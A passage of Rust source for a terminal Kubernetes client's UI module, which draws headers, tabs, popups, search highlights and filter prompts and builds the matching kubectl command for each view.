mod add_file;
mod analysis;
mod confirm;
mod contexts;
mod describe;
mod drain;
mod edit;
mod failure;
mod forward;
mod guard;
mod help;
mod jump;
mod logs;
mod nodes;
mod overview;
mod pods;
mod problems;
mod resources;
mod scale;
mod undo;
mod yaml;

use std::borrow::Cow;
use std::ops::Range;

use kube::core::Expression;
use ratatui::Frame;
use ratatui::buffer::CellWidth;
use ratatui::layout::{Alignment, Constraint, Layout, Margin, Position, Rect, Size};
use ratatui::style::Style;
use ratatui::text::{Line, Span};
use ratatui::widgets::{
    Block, BorderType, Borders, Clear, HighlightSpacing, Paragraph, Row, Scrollbar,
    ScrollbarOrientation, ScrollbarState, Table, Tabs, Wrap,
};

use crate::app::{
    App, LOGIN_WAIT, Subject, TABS, Tab, aim, asked_forward, denied_nodes, entry, hard_wrap,
    has_unreadable, is_protected, login_notice, match_ranges, namespace_command, number,
    offers_approve, offers_cordon, offers_delete, offers_drain, offers_forward, offers_pods_of,
    offers_restart, offers_run_now, offers_scale, offers_shell, offers_suspend, offers_undo,
    own_scope, pod_filter, pod_scope, q_quits, restart_owner, selected_subject, shown_status,
    table_len, undo_offer, unread_nodes, visible_nodes,
};
use crate::audit::told_name;
use crate::k8s::{RowFilter, ShellCommand, filtered_list, named_command, strip_control};
use crate::ops::Op;
use crate::theme::Theme;
use add_file::draw_add_file;
use analysis::draw_analysis;
use confirm::{draw_confirm, draw_status};
use contexts::draw_contexts;
use describe::draw_describe;
pub(crate) use failure::command_rows;
use failure::{draw_failure, draw_fallback, fallback_lines, stale_notice, state};
use guard::draw_name_prompt;
use help::draw_help;
use jump::draw_jump;
use k8s_openapi::jiff::Timestamp;
use logs::{PICKER_HINTS, draw_containers, draw_logs};
use nodes::{CAN_I_LIST_NODES, draw_nodes};
use overview::draw_overview;
use pods::draw_pods;
use problems::draw_problems;
pub use problems::wrap;
use resources::draw_resources;
use scale::draw_scale;
use undo::{cells, fit_end};
pub use undo::{fit_place, fit_start};
use yaml::draw_yaml;

const MIN_WIDTH: u16 = 80;
const MIN_HEIGHT: u16 = 24;
const WIDE: u16 = 120;
const HEADER_GAP: u16 = 2;
const WORDS_GAP: &str = "   ";
const LABEL_GAP: &str = "  ";
const TIGHT_LABEL_GAP: &str = " ";
const CONTEXT_MIN: usize = 12;
const CONTEXT_LEAST: usize = 4;
const NAMESPACE_MIN: usize = 4;
const PARITY: &str = "kubectl parity";
const MARKER: &str = "▶";
const MARKER_WIDTH: usize = 1;

fn title(tab: Tab) -> &'static str {
    match tab {
        Tab::Overview => "Overview",
        Tab::Nodes => "Nodes",
        Tab::Pods => "Pods",
        Tab::Problems => "Problems",
        Tab::Analysis => "Analysis",
        Tab::Resources => "Resources",
    }
}

// A request may have hidden or unseen characters in its name: the line would read, and be copied,
// as the approval of another one.
fn dialog_command(op: &Op) -> ShellCommand {
    match op {
        Op::ApproveCsr { name, .. } if told_name(name) != *name => "kubectl get csr".into(),
        // kubectl refuses to create a Job without a name.
        Op::RunNow { run: None, .. } => ShellCommand::default(),
        _ => op.kubectl(),
    }
}

pub fn command(app: &App) -> ShellCommand {
    match asked_command(app) {
        Some(asked) => aim(app, asked),
        None => match &app.contexts {
            Some(p) => contexts::command(p),
            None => aim(app, view_command(app)),
        },
    }
}

// Of the dialog that is open.
fn asked_command(app: &App) -> Option<ShellCommand> {
    if let Some(c) = &app.confirm {
        return Some(dialog_command(&c.op));
    }
    if let Some(open) = asked_forward(app) {
        return Some(open.op.kubectl());
    }
    let op = app.scale.as_ref()?.op()?;
    Some(op.kubectl())
}

// Of every pod the user may read.
fn read_pods(app: &App) -> ShellCommand {
    match &app.fallback {
        None => "kubectl get pods -A".into(),
        Some(f) => ShellCommand::from("kubectl get pods").namespace(Some(&f.namespace)),
    }
}

fn overview_command(app: &App) -> ShellCommand {
    // `cluster-info` reads the Services of kube-system, and its 403 would end the line.
    let cluster = match app.fallback {
        None => "kubectl cluster-info && ",
        Some(_) => "kubectl version && ",
    };
    let nodes = match denied_nodes(app) {
        None => "kubectl describe nodes && ",
        Some(_) => "",
    };
    ShellCommand::from(cluster)
        .then(nodes)
        .join(&read_pods(app))
}

// After a denied namespace not the read, which failed, but the line that helps: `C` copies it.
fn first_load_command(app: &App) -> ShellCommand {
    match app.failure.as_ref().map(|f| &f.kind) {
        Some(crate::k8s::ApiFailure::DeniedIn(_)) => namespace_command(app),
        _ => "kubectl cluster-info".into(),
    }
}

fn view_command(app: &App) -> ShellCommand {
    match app.tab {
        _ if app.overview.is_none() => first_load_command(app),
        _ if app.yaml.is_some() => app
            .yaml
            .as_ref()
            .map_or_else(ShellCommand::default, yaml::command),
        _ if app.describe.is_some() => app
            .describe
            .as_ref()
            .map_or_else(ShellCommand::default, describe::command),
        _ if app.log.is_some() => app
            .log
            .as_ref()
            .map_or_else(ShellCommand::default, logs::command),
        Tab::Overview => overview_command(app),
        Tab::Nodes if denied_nodes(app).is_some() => CAN_I_LIST_NODES.into(),
        Tab::Nodes => match visible_nodes(app).get(app.selected) {
            Some(node) if app.detail => named_command(
                "kubectl describe node",
                &[&node.name],
                ShellCommand::default(),
            ),
            _ => filtered_list("kubectl get nodes -o wide".into(), &app.node_filter),
        },
        Tab::Pods => pods::command(app),
        Tab::Problems => problems::command(app),
        Tab::Analysis => analysis::command(app),
        Tab::Resources => resources::command(app),
    }
}

fn inset(area: Rect) -> Rect {
    area.inner(Margin::new(1, 0))
}

pub fn fits(width: u16, height: u16) -> bool {
    width >= MIN_WIDTH && height >= MIN_HEIGHT
}

fn frame_areas(area: Rect) -> [Rect; 7] {
    Layout::vertical([
        Constraint::Length(1),
        Constraint::Length(1),
        Constraint::Length(1),
        Constraint::Min(0),
        Constraint::Length(1),
        Constraint::Length(1),
        Constraint::Length(1),
    ])
    .areas(area)
}

// Of the question before a file is added: its rows, and how many of them a window of `size` shows.
pub fn question_rows(app: &App, size: Size) -> Option<(usize, usize)> {
    let [_, _, _, body, ..] = frame_areas(Rect::from((Position::ORIGIN, size)));
    let (_, [_, body]) = stale_notice_areas(body, app);
    add_file::question_rows(app, body)
}

pub fn draw(frame: &mut Frame, app: &App) {
    let area = frame.area();
    if !fits(area.width, area.height) {
        return too_small(frame, area, app);
    }
    let [header, tabs, top_rule, body, bottom_rule, dollar, keys] = frame_areas(area);
    let t = &app.theme;
    draw_header(frame, header, app, t);
    draw_tabs(frame, tabs, app);
    let rule = Block::new().borders(Borders::TOP).border_style(t.border);
    frame.render_widget(&rule, top_rule);
    frame.render_widget(&rule, bottom_rule);
    if let Some(status) = shown_status(app) {
        draw_status(frame, bottom_rule, status, t);
    }
    let whole_body = body;
    let body = draw_stale_notice(frame, body, app);
    draw_view(frame, body, app);
    if let Some(add) = &app.add_file {
        draw_add_file(frame, body, app, add);
    } else if let Some(p) = &app.contexts {
        draw_contexts(frame, body, app, p);
    }
    if let Some(jump) = &app.jump {
        draw_jump(frame, body, jump, t);
    }
    if let Some(pick) = &app.shell_pick {
        draw_containers(frame, body, (&pick.targets, None, false), pick.at, t);
    }
    draw_dialog(frame, whole_body, app);
    if let Some(p) = &app.name_prompt {
        draw_name_prompt(frame, body, app, p);
    }
    if app.help {
        draw_help(frame, whole_body, app);
    }
    draw_command(frame, dollar, &command(app), t);
    draw_key_line(frame, keys, app);
}

fn draw_dialog(frame: &mut Frame, body: Rect, app: &App) {
    if let Some(c) = &app.confirm {
        draw_confirm(frame, body, app, c);
    } else if let Some(open) = asked_forward(app) {
        forward::draw_stop(frame, body, app, open);
    } else if let Some(input) = &app.scale {
        draw_scale(frame, body, app, input);
    }
}

// The notice lines, with their place and the body that is left under them.
fn stale_notice_areas(body: Rect, app: &App) -> (Vec<Line<'static>>, [Rect; 2]) {
    let room = usize::from(body.width).saturating_sub(2);
    let login = login_notice(app);
    let notice = if login.is_empty() {
        stale_notice(app).into_iter().collect()
    } else {
        login
    };
    let lines: Vec<Line> = notice
        .iter()
        .map(|text| Line::styled(format!(" {}", fit_end(text, room)), app.theme.error))
        .collect();
    let rows = Constraint::Length(height(&lines));
    let areas = Layout::vertical([rows, Constraint::Min(0)]).areas(body);
    (lines, areas)
}

fn draw_stale_notice(frame: &mut Frame, body: Rect, app: &App) -> Rect {
    let (lines, [above, rest]) = stale_notice_areas(body, app);
    frame.render_widget(Paragraph::new(lines), inset(above));
    rest
}

fn draw_view(frame: &mut Frame, body: Rect, app: &App) {
    let t = &app.theme;
    match (&app.overview, app.tab) {
        (Some(_), _) if app.yaml.is_some() => {
            if let Some(view) = &app.yaml {
                draw_yaml(frame, body, app, view);
            }
        }
        (Some(_), _) if app.describe.is_some() => {
            if let Some(view) = &app.describe {
                draw_describe(frame, body, app, view);
            }
        }
        (Some(_), _) if app.log.is_some() => {
            if let Some(view) = &app.log {
                draw_logs(frame, body, app, view);
            }
        }
        (Some(o), Tab::Overview) => draw_overview(frame, body, app, o),
        (Some(_), Tab::Nodes) => draw_nodes(frame, body, app),
        (Some(_), Tab::Pods) => draw_pods_tab(frame, body, app, app.now),
        (Some(_), Tab::Problems) => draw_problems(frame, body, app),
        (Some(_), Tab::Analysis) => draw_analysis(frame, body, app),
        (Some(_), Tab::Resources) => draw_resources(frame, body, app),
        _ => match &app.failure {
            Some(failure) if !app.login_wait => draw_failure(frame, body, app, failure),
            _ => draw_placeholder(frame, body, app, t),
        },
    }
}

fn draw_key_line(frame: &mut Frame, keys: Rect, app: &App) {
    let t = &app.theme;
    match (&app.yaml, &app.describe, &app.log) {
        _ if app.help || app.name_prompt.is_some() => draw_keys(frame, keys, &hints(app), t),
        (Some(view), _, _) => draw_keys(frame, keys, &yaml::hints(app, view), t),
        (None, Some(view), _) => draw_keys(frame, keys, &describe::hints(app, view), t),
        (None, None, Some(view)) => draw_keys(frame, keys, &logs::hints(app, view), t),
        (None, None, None) => draw_keys(frame, keys, &hints(app), t),
    }
}

fn draw_pods_tab(frame: &mut Frame, body: Rect, app: &App, now: Timestamp) {
    let Some(fallback) = &app.fallback else {
        return draw_pods(frame, body, body, app, now);
    };
    let lines = fallback_lines(app, fallback, body.width);
    let height = u16::try_from(lines.len() + usize::from(POPUP_BORDERS)).unwrap_or(u16::MAX);
    let [notice, table] =
        Layout::vertical([Constraint::Length(height), Constraint::Min(0)]).areas(body);
    draw_fallback(frame, notice, &lines, &app.theme);
    draw_pods(frame, table, body, app, now);
}

fn scope(app: &App) -> Option<&str> {
    match app.tab {
        Tab::Resources => {
            let namespaced = entry(app.resources.kind).namespaced;
            app.scope.as_deref().filter(|_| namespaced)
        }
        // The reports ignore the namespace picked on Pods.
        Tab::Analysis => own_scope(app).filter(|_| app.fallback.is_some()),
        Tab::Pods => pod_scope(app),
        Tab::Overview | Tab::Nodes | Tab::Problems => own_scope(app),
    }
}

#[derive(Clone, Copy)]
struct HeaderParts<'a> {
    server: bool,
    version: bool,
    forwards: Option<&'a str>,
    label_gap: &'static str,
}

struct Header<'a> {
    left: Line<'a>,
    // The name of the context and the gap after it; empty when there is no name.
    label: Vec<Span<'static>>,
}

impl Header<'_> {
    fn width(&self) -> usize {
        let label: usize = self.label.iter().map(Span::width).sum();
        self.left.width() + usize::from(HEADER_GAP) + label
    }
}

fn context_name(app: &App) -> &str {
    let read = app.overview.as_ref().map(|o| o.context.as_str());
    read.unwrap_or(&app.context)
}

fn context_label(name: &str, width: usize, gap: &'static str, t: &Theme) -> Vec<Span<'static>> {
    if name.is_empty() {
        return vec![];
    }
    let name = match cells(name) <= width {
        true => name.to_owned(),
        false => format!("{}…", hard_wrap(name, width - 1, width)[0]),
    };
    let label = Span::styled(format!(" {name} "), t.tab_selected);
    vec![label, Span::raw(gap)]
}

fn header_left<'a>(
    app: &'a App,
    wide: bool,
    ns_width: usize,
    parts: HeaderParts<'a>,
    t: &Theme,
) -> Line<'a> {
    let (server, version) = match &app.overview {
        Some(o) => (o.server.as_str(), Some(o.k8s_version.as_str())),
        None => (app.server.as_str(), None),
    };
    let server = (wide && parts.server && !server.is_empty()).then_some(server);
    let version = version.filter(|_| parts.version);
    let version_label = if wide { "kubernetes " } else { "" };
    let ns = scope(app).map(|ns| Cow::from(fit_text(ns, ns_width)));
    let ns_label = match app.fallback {
        Some(_) => "scope: ns ",
        None => "ns ",
    };
    let items = [
        ("cluster ", server.map(Cow::from), t.text),
        (version_label, version.map(Cow::from), t.text),
        (ns_label, ns, t.text),
        ("", parts.forwards.map(Cow::from), t.accent),
    ];
    let mut spans = vec![
        Span::styled("⬢ k8rs", t.accent),
        Span::styled(" │", t.border),
    ];
    let mut gap = " ";
    for (label, text, style) in items {
        let Some(text) = text else { continue };
        spans.push(Span::raw(gap));
        spans.push(Span::styled(label, t.muted));
        spans.push(Span::styled(text, style));
        gap = "  ";
    }
    Line::from(spans)
}

// The cluster address goes first, then the names of the forwards, then their number stands alone
// and the rest is cut.
fn header<'a>(
    app: &'a App,
    wide: bool,
    room: usize,
    forwards: &'a [String],
    t: &Theme,
) -> Header<'a> {
    let Some((number, names)) = forwards.split_last() else {
        return cut_header(app, wide, room, None, t);
    };
    let with = |text: &'a String, server| {
        let parts = HeaderParts {
            server,
            version: true,
            forwards: Some(text),
            label_gap: LABEL_GAP,
        };
        Header {
            left: header_left(app, wide, usize::MAX, parts, t),
            label: context_label(context_name(app), usize::MAX, LABEL_GAP, t),
        }
    };
    let first = names.first().map(|all| with(all, true));
    let shorter = names.iter().map(|text| with(text, false));
    first
        .into_iter()
        .chain(shorter)
        .find(|header| header.width() <= room)
        .unwrap_or_else(|| cut_header(app, wide, room, Some(number), t))
}

// The cluster address goes first, then a cell of the gap, then the context name is cut, then the namespace; the version
// goes when nothing readable of the namespace would be left, then more of the context name.
fn cut_header<'a>(
    app: &'a App,
    wide: bool,
    room: usize,
    forwards: Option<&'a str>,
    t: &Theme,
) -> Header<'a> {
    let context = context_name(app);
    let build = |context_width, ns_width, parts: HeaderParts<'a>| Header {
        left: header_left(app, wide, ns_width, parts, t),
        label: context_label(context, context_width, parts.label_gap, t),
    };
    let parts = |server, version, label_gap| HeaderParts {
        server,
        version,
        forwards,
        label_gap,
    };
    for server in [true, false] {
        let full = build(usize::MAX, usize::MAX, parts(server, true, LABEL_GAP));
        if full.width() <= room {
            return full;
        }
    }
    let tight = |version| parts(false, version, TIGHT_LABEL_GAP);
    let len = cells(context);
    let ns_len = scope(app).map_or(0, |ns| ns.chars().count());
    let widths = |parts, least| {
        let all = build(usize::MAX, usize::MAX, parts).width();
        let over = all.saturating_sub(room);
        let kept = len.saturating_sub(over).max(len.min(least));
        (kept, ns_len.saturating_sub(over.saturating_sub(len - kept)))
    };
    for parts in [tight(true), tight(false)] {
        let (kept, ns_kept) = widths(parts, CONTEXT_MIN);
        let cut = build(kept, ns_kept, parts);
        if ns_kept >= ns_len.min(NAMESPACE_MIN) && cut.width() <= room {
            return cut;
        }
    }
    let shortest = build(CONTEXT_MIN, NAMESPACE_MIN, tight(false)).width();
    let least = len
        .min(CONTEXT_MIN)
        .saturating_sub(shortest.saturating_sub(room));
    let (kept, ns_kept) = widths(tight(false), least.max(CONTEXT_LEAST));
    build(kept, ns_kept, tight(false))
}

// The words left of the connection state: what stands in the way of a write.
fn write_words(app: &App) -> String {
    let protected = is_protected(app);
    let own = match app.writes_on {
        true => "writes ON",
        false => "writes off",
    };
    let words = [
        (protected, "PROTECTED"),
        (app.name_clash, "name clash"),
        (app.read_only, "read-only"),
        (protected && !app.name_clash && !app.read_only, own),
    ];
    let shown = words
        .into_iter()
        .filter(|(on, _)| *on)
        .map(|(_, word)| word);
    shown.collect::<Vec<_>>().join(" · ")
}

fn draw_header(frame: &mut Frame, area: Rect, app: &App, t: &Theme) {
    let row = area;
    let area = inset(area);
    let (label, style) = state(app, t);
    let words = write_words(app);
    let gap = if words.is_empty() { "" } else { WORDS_GAP };
    let words_style = if app.name_clash { t.warn } else { t.muted };
    let state = [
        Span::styled(words, words_style),
        Span::raw(gap),
        Span::styled(label, style),
    ];
    let taken: usize = state.iter().map(Span::width).sum();
    let room = usize::from(area.width).saturating_sub(taken);
    let wide = area.width + 2 >= WIDE;
    let forwards = forward::header_texts(&app.forwards);
    let Header { left, mut label } = header(app, wide, room, &forwards, t);
    label.extend(state);
    let right = Line::from(label);
    let [start, side] = Layout::horizontal([
        Constraint::Fill(1),
        Constraint::Length(right.width() as u16),
    ])
    .spacing(HEADER_GAP)
    .areas(area);
    frame.render_widget(left, start);
    frame.render_widget(right, side);
    if is_protected(app) {
        frame.buffer_mut().set_style(row, t.protected);
    }
}

fn draw_tabs(frame: &mut Frame, area: Rect, app: &App) {
    let selected = TABS.iter().position(|&tab| tab == app.tab);
    let titles = TABS
        .iter()
        .map(|&tab| format!(" {} {} ", number(tab), title(tab)))
        .collect();
    let t = &app.theme;
    frame.render_widget(tab_row(titles, selected, t.tab_selected, t), inset(area));
}

fn tab_row(
    titles: Vec<String>,
    selected: Option<usize>,
    highlight: Style,
    t: &Theme,
) -> Tabs<'static> {
    Tabs::new(titles)
        .select(selected)
        .padding("", "")
        .divider(" ")
        .style(t.text)
        .highlight_style(highlight)
}

// ponytail: counts chars, not display width; wide (CJK) names may still overflow by a cell.
pub(crate) fn fit_text(s: &str, width: usize) -> String {
    if s.chars().count() <= width {
        return s.to_owned();
    }
    let kept: String = s.chars().take(width.saturating_sub(1)).collect();
    format!("{}…", strip_control(&kept))
}

// How much of a line stays before a match that is right of the edge.
const MATCH_LEAD: usize = 5;

// Where the shown part of `text` starts, so that its first match is on screen: never inside a
// letter. Counted in cells, because a wide (CJK) letter takes two.
fn match_start(text: &str, first: &Range<usize>, width: usize) -> usize {
    let cells = |part: &str| usize::from(part.cell_width());
    let room = width.saturating_sub(1);
    let total = cells(text);
    if total <= width || cells(&text[..first.end]) <= room {
        return 0;
    }
    let lead = cells(&text[..first.start]).saturating_sub(MATCH_LEAD);
    let skip = lead.min(total - room);
    let (mut start, mut skipped) = (0, 0);
    for letter in Span::raw(text).styled_graphemes(Style::default()) {
        let end = start + letter.symbol.len();
        if skipped >= skip || end > first.start {
            break;
        }
        (start, skipped) = (end, skipped + cells(letter.symbol));
    }
    start
}

// `part`, which starts at byte `at` of the text the ranges count in, with those ranges marked.
// Whole letters are marked: an accent in a span of its own would be lost.
fn marked_spans(
    part: &str,
    mut at: usize,
    ranges: &[Range<usize>],
    style: Style,
    t: &Theme,
) -> Vec<Span<'static>> {
    let mut spans: Vec<(String, bool)> = Vec::new();
    for letter in Span::raw(part).styled_graphemes(Style::default()) {
        let end = at + letter.symbol.len();
        let marked = ranges
            .iter()
            .take_while(|r| r.start < end)
            .any(|r| at < r.end);
        match spans.last_mut() {
            Some((part, same)) if *same == marked => part.push_str(letter.symbol),
            _ => spans.push((letter.symbol.to_owned(), marked)),
        }
        at = end;
    }
    let styled = spans.into_iter().map(|(part, marked)| {
        let style = if marked {
            style.patch(t.selected)
        } else {
            style
        };
        Span::styled(part, style)
    });
    styled.collect()
}

// `text` as `fit_text` cuts it, with each match of the search marked.
pub(crate) fn marked_line(
    text: &str,
    query: &str,
    width: usize,
    style: Style,
    t: &Theme,
) -> Line<'static> {
    let ranges = match_ranges(text, query);
    let Some(first) = ranges.first() else {
        return Line::styled(fit_text(text, width), style);
    };
    let start = match_start(text, first, width);
    let before = if start > 0 { "…" } else { "" };
    let shown = fit_text(&text[start..], width - before.chars().count());
    let before = (start > 0).then(|| Span::styled(before, style));
    let spans = marked_spans(&shown, start, &ranges, style, t);
    Line::from_iter(before.into_iter().chain(spans))
}

const SEARCH_HINTS: [&str; 4] = [
    "type to search",
    "⏎ keep",
    "esc clear",
    "↑↓ previous / next",
];

// What `Esc` does in a view, in its bottom border.
fn esc_label(typing: bool, searched: bool) -> &'static str {
    match (typing, searched) {
        (true, _) => " esc clear ",
        (false, true) => " esc clear search ",
        (false, false) => " esc close ",
    }
}

// Which of the lines found is the current one, and how many there are.
fn search_note(query: &str, matches: &[u64], line: Option<u64>) -> String {
    if query.is_empty() {
        return String::new();
    }
    let lines = match matches.len() {
        0 => return "no match".into(),
        1 => "1 line".into(),
        n => format!("{n} lines"),
    };
    let current = matches.iter().position(|&m| Some(m) == line);
    current.map_or(lines.clone(), |at| format!("{} of {lines}", at + 1))
}

// `▶` in the first column of the current line of a search, when it is on screen; `first` is the
// number of the line at the top.
fn draw_current(frame: &mut Frame, area: Rect, line: Option<u64>, first: u64, t: &Theme) {
    let row = line.and_then(|line| line.checked_sub(first));
    let row = row.and_then(|row| u16::try_from(row).ok());
    if let Some(row) = row.filter(|&row| row < area.height) {
        let at = Rect::new(area.x, area.y + row, 1, 1);
        frame.render_widget(Span::styled(MARKER, t.text), at);
    }
}

// " / " before the text and the cursor after it.
const PROMPT_FRAME: usize = 4;

// The `/` prompt in the last row of `inner`, while a filter is typed or kept; gives back the rest.
fn draw_filter_prompt(
    frame: &mut Frame,
    inner: Rect,
    (text, typing): (&str, bool),
    t: &Theme,
) -> Rect {
    if !typing && text.is_empty() {
        return inner;
    }
    let note = match text.is_empty() {
        true => "a name, or a label: app=web",
        false => "",
    };
    draw_prompt(frame, inner, (text, typing), note, t);
    Rect {
        height: inner.height.saturating_sub(1),
        ..inner
    }
}

// `kind` is one row of the list: "pod".
fn no_match_lines(kind: &str, filter: &str) -> Vec<(String, bool)> {
    let whole = "A label needs its whole value: app=web.";
    let mut lines = match RowFilter::of(filter) {
        RowFilter::Name(name) => vec![(format!("No {kind} name contains \"{name}\"."), true)],
        RowFilter::Unfinished => vec![("Write a label as key=value.".into(), true)],
        RowFilter::Labels(selector) => {
            let labels = strip_control(&selector.to_string());
            let verb = match labels.contains([',', '!']) {
                true => "matches",
                false => "has the label",
            };
            let found = (format!("No {kind} {verb} {labels}."), true);
            let equal = |e| matches!(e, Expression::Equal(..));
            match selector.into_iter().any(equal) {
                true => vec![found, (whole.into(), false)],
                false => vec![found],
            }
        }
    };
    lines.extend([
        (String::new(), false),
        ("esc  clear the filter".into(), false),
    ]);
    lines
}

fn draw_prompt(
    frame: &mut Frame,
    inner: Rect,
    (text, typing): (&str, bool),
    note: &str,
    t: &Theme,
) {
    let area = Rect {
        y: inner.bottom().saturating_sub(1),
        height: 1,
        ..inner
    };
    let cursor = if typing { "█" } else { "" };
    let note = match (note.is_empty(), text.is_empty()) {
        (true, _) => String::new(),
        (false, true) => format!(" {note}"),
        (false, false) => format!("{WORDS_GAP}{note}"),
    };
    let room = usize::from(area.width).saturating_sub(PROMPT_FRAME + note.chars().count());
    let text = strip_control(text);
    let shown = match typing {
        true => fit_start(&text, room),
        false => fit_text(&text, room),
    };
    let line = Line::from(vec![
        Span::styled(" / ", t.muted),
        Span::styled(shown, t.text),
        Span::styled(cursor, t.text),
        Span::styled(note, t.muted),
    ]);
    frame.render_widget(line, area);
}

// --- START FEATURE: format-age ---
// kubectl's HumanDuration (apimachinery pkg/util/duration/duration.go), thresholds copied
// as they are, so AGE columns read the same as `kubectl get`.
pub(crate) fn format_age(created: Timestamp, now: Timestamp) -> String {
    let secs = now.duration_since(created).as_secs();
    if secs < -1 {
        return "<invalid>".into();
    }
    format_seconds(secs.max(0))
}

pub(crate) fn format_seconds(secs: i64) -> String {
    let (minutes, hours) = (secs / 60, secs / 3600);
    let (days, years) = (hours / 24, hours / 24 / 365);
    let two = |a: i64, unit_a: &str, b: i64, unit_b: &str| match b {
        0 => format!("{a}{unit_a}"),
        _ => format!("{a}{unit_a}{b}{unit_b}"),
    };
    match () {
        () if secs < 120 => format!("{secs}s"),
        () if minutes < 10 => two(minutes, "m", secs % 60, "s"),
        () if minutes < 180 => format!("{minutes}m"),
        () if hours < 8 => two(hours, "h", minutes % 60, "m"),
        () if hours < 48 => format!("{hours}h"),
        () if hours < 24 * 8 => two(days, "d", hours % 24, "h"),
        () if hours < 24 * 365 * 2 => format!("{days}d"),
        () if hours < 24 * 365 * 8 => two(years, "y", days % 365, "d"),
        () => format!("{years}y"),
    }
}
// --- END FEATURE: format-age ---

fn titled_block<'a>(name: impl Into<Cow<'a, str>>, t: &Theme) -> Block<'a> {
    styled_title_block(name, t.text, t)
}

fn styled_title_block<'a>(name: impl Into<Cow<'a, str>>, style: Style, t: &Theme) -> Block<'a> {
    Block::bordered()
        .border_type(BorderType::Rounded)
        .border_style(t.border)
        .title(Line::from(vec![
            Span::styled("─ ", t.border),
            Span::styled(name, style),
            Span::styled(" ", t.border),
        ]))
}

// A block that closes with a key, named in its bottom border.
fn view_block<'a>(name: impl Into<Cow<'a, str>>, keys: &'a str, t: &Theme) -> Block<'a> {
    titled_block(name, t).title_bottom(
        Line::from(vec![
            Span::styled(keys, t.muted),
            Span::styled("─", t.border),
        ])
        .right_aligned(),
    )
}

fn popup_block<'a>(name: impl Into<Cow<'a, str>>, keys: &'a str, t: &Theme) -> Block<'a> {
    view_block(name, keys, t).style(t.popup)
}

// A detail popup's text; `cut` are the rows it gives up first when it is too high (`fit_popup`).
struct PopupText {
    top: Vec<Line<'static>>,
    cut: Vec<Line<'static>>,
    place: Vec<Line<'static>>,
    end: Vec<Line<'static>>,
}

const POPUP_BORDERS: u16 = 2;
const DELETE_ROW: &str = "  Delete  delete this pod";

// The rows of keys that work on what the popup shows (`detail_key`), with their two columns of
// indent. The owner's row is there once the owner is known.
fn popup_keys(app: &App) -> Vec<String> {
    let read = match selected_subject(app) {
        Some(Subject::Pod { .. }) => {
            let shell = if offers_shell(app) { "    e shell" } else { "" };
            let forward = match offers_forward(app) {
                true if shell.is_empty() => "    w forward a port",
                true => "   w forward a port",
                false => "",
            };
            format!("  l logs     d describe   y YAML{shell}{forward}")
        }
        Some(Subject::Node { .. }) => {
            let cordon = offers_cordon(app).map_or("", |cordon| match cordon {
                true => "   o close to new pods",
                false => "   o open to new pods",
            });
            let drain = if offers_drain(app) { "   i drain" } else { "" };
            format!("  d describe   y YAML{cordon}{drain}")
        }
        Some(Subject::Kind { .. }) | None => return Vec::new(),
    };
    let owner = restart_owner(app).map(|t| {
        let scale = if t.kind.can_scale() {
            "  s scale    "
        } else {
            ""
        };
        let owner = t.kind.kind();
        format!("  t restart{scale}  m edit    on the {owner} {}", t.label())
    });
    let delete = offers_delete(app).then(|| DELETE_ROW.to_owned());
    let undo = undo_offer(app).map(undo::key_row);
    let rows = undo.into_iter().chain([read]).chain(owner);
    rows.chain(delete).collect()
}

// The rule stands above the keys.
fn popup_chrome(app: &App) -> u16 {
    let keys = popup_keys(app).len();
    let rule = usize::from(keys > 0);
    POPUP_BORDERS + u16::try_from(keys + rule).unwrap_or(u16::MAX)
}

// The rows of `top` that say what the popup is for: the status and the start of its meaning.
const POPUP_HEAD: usize = 3;

// The text in `room` rows: blank lines go first (always when not `roomy`), then `cut` and the
// rows of `top` below its head, with one `…` row for both, then `place`, the `…` row and the
// meaning. The status and `end` stay.
fn fit_popup(text: PopupText, roomy: bool, room: usize) -> Vec<Line<'static>> {
    let mut parts = [text.top, text.cut, text.place, text.end];
    if !roomy || parts.iter().map(Vec::len).sum::<usize>() > room {
        parts
            .iter_mut()
            .for_each(|p| p.retain(|line| line.width() > 0));
    }
    let [mut head, cut, mut place, end] = parts;
    let mut middle = head.split_off(POPUP_HEAD.min(head.len()));
    middle.extend(cut);
    let mut over = (head.len() + middle.len() + place.len() + end.len()).saturating_sub(room);
    if over > 0 && !middle.is_empty() {
        let kept = middle.len().saturating_sub(over + 1);
        over = (over + kept + 1).saturating_sub(middle.len());
        middle.truncate(kept);
        middle.push(Line::raw("    …"));
    }
    for part in [&mut place, &mut middle] {
        let gone = over.min(part.len());
        part.drain(..gone);
        over -= gone;
    }
    head.truncate(head.len().saturating_sub(over).max(1));
    let rows = [head, middle, place, end].into_iter().flatten();
    rows.take(room).collect()
}

fn draw_popup(frame: &mut Frame, area: Rect, title: String, lines: Vec<Line<'static>>, app: &App) {
    let t = &app.theme;
    frame.render_widget(Clear, area);
    let block = popup_block(title, " esc close ", t);
    frame.render_widget(Paragraph::new(lines).style(t.popup).block(block), area);
    let keys = popup_keys(app);
    if keys.is_empty() {
        return;
    }
    let room = usize::from(area.width.saturating_sub(POPUP_BORDERS));
    let rule = Line::styled(format!("├{}┤", "─".repeat(room)), t.border);
    let rows = keys.iter().map(|row| fit_text(row, room.saturating_sub(1)));
    let rows: Vec<Line> = rows.map(|row| Line::styled(row, t.text)).collect();
    // Above the bottom border.
    let high = height(&rows);
    let y = area.bottom().saturating_sub(high + 1);
    let at = |y, height| Rect { y, height, ..area };
    frame.render_widget(rule, at(y.saturating_sub(1), 1));
    frame.render_widget(Paragraph::new(rows), inset(at(y, high)));
}

fn selectable_table<'a>(
    rows: impl IntoIterator<Item = Row<'a>>,
    header: Option<Row<'a>>,
    widths: &[usize],
    spacing: usize,
    t: &Theme,
) -> Table<'a> {
    let constraints = widths
        .iter()
        .map(|&w| Constraint::Length(u16::try_from(w).unwrap_or(u16::MAX)));
    let table = Table::new(rows, constraints);
    let table = match header {
        Some(header) => table.header(header),
        None => table,
    };
    table
        .column_spacing(u16::try_from(spacing).unwrap_or(1))
        .highlight_symbol(MARKER)
        .highlight_spacing(HighlightSpacing::Always)
        .row_highlight_style(t.selected)
}

// Centred lines in a block's body; `true` marks the main line, the rest are muted.
fn draw_message(frame: &mut Frame, body: Rect, lines: &[(String, bool)], t: &Theme) {
    let width = usize::from(body.width);
    let lines: Vec<Line> = lines
        .iter()
        .map(|(text, main)| {
            Line::styled(fit_text(text, width), if *main { t.text } else { t.muted })
        })
        .collect();
    let height = height(&lines);
    let text = Paragraph::new(lines).alignment(Alignment::Center);
    frame.render_widget(text, body.centered_vertically(Constraint::Length(height)));
}

fn draw_scrollbar(frame: &mut Frame, area: Rect, selected: usize, len: usize, t: &Theme) {
    let mut state = ScrollbarState::new(len).position(selected);
